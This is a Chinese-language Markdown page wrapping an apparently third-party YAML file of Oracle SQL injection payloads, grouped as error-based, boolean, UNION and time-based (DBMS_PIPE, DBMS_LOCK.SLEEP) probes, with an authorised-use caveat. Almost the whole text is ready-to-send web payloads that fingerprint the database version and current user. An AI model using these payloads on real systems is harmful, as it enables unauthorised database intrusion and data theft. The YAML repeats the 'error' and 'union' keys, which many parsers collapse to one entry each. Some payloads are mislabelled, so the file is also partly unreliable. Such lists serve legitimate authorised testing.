# Oracle SQL 注入载荷

按 DBMS 标记的 Oracle 报错与布尔载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# Oracle-specific SQLi payloads
seeds:
  sqli:
    error:
      - raw: "' AND 1=UTL_INADDR.GET_HOST_ADDRESS(CHR(97))-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "1' AND 1=TO_NUMBER((SELECT banner FROM v$version WHERE rownum=1))-- "
        dbms: "Oracle"
        ctx: ["numeric"]
      - raw: "'; SELECT 1 FROM dual-- "
        dbms: "Oracle"
        ctx: ["string"]
    boolean_true:
      - raw: "' AND 1=1 AND ROWNUM=1-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "1 AND 1=1 AND ROWNUM=1-- "
        dbms: "Oracle"
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND 1=2 AND ROWNUM=1-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "1 AND 1=2 AND ROWNUM=1-- "
        dbms: "Oracle"
        ctx: ["numeric"]
    union:
      - raw: "' UNION SELECT NULL FROM dual-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "' UNION SELECT NULL,NULL FROM dual-- "
        dbms: "Oracle"
        ctx: ["string"]
    error:
      - raw: "' AND 1=TO_NUMBER((SELECT banner FROM v$version WHERE rownum=1))-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "1' AND 1=UTL_INADDR.GET_HOST_NAME('1.1.1.1')-- "
        dbms: "Oracle"
        ctx: ["numeric"]
    time_oracle:
      - raw: "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- "
        dbms: "Oracle"
      - raw: "1' AND DBMS_LOCK.SLEEP(3)-- "
        dbms: "Oracle"
    union:
      - raw: "' UNION SELECT user,2 FROM dual-- "
        dbms: "Oracle"
        ctx: ["string"]
      - raw: "' UNION SELECT banner,2 FROM v$version WHERE rownum=1-- "
        dbms: "Oracle"
        ctx: ["string"]
```

整理自 aimy-skill 的 `payload_seeds/oracle.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
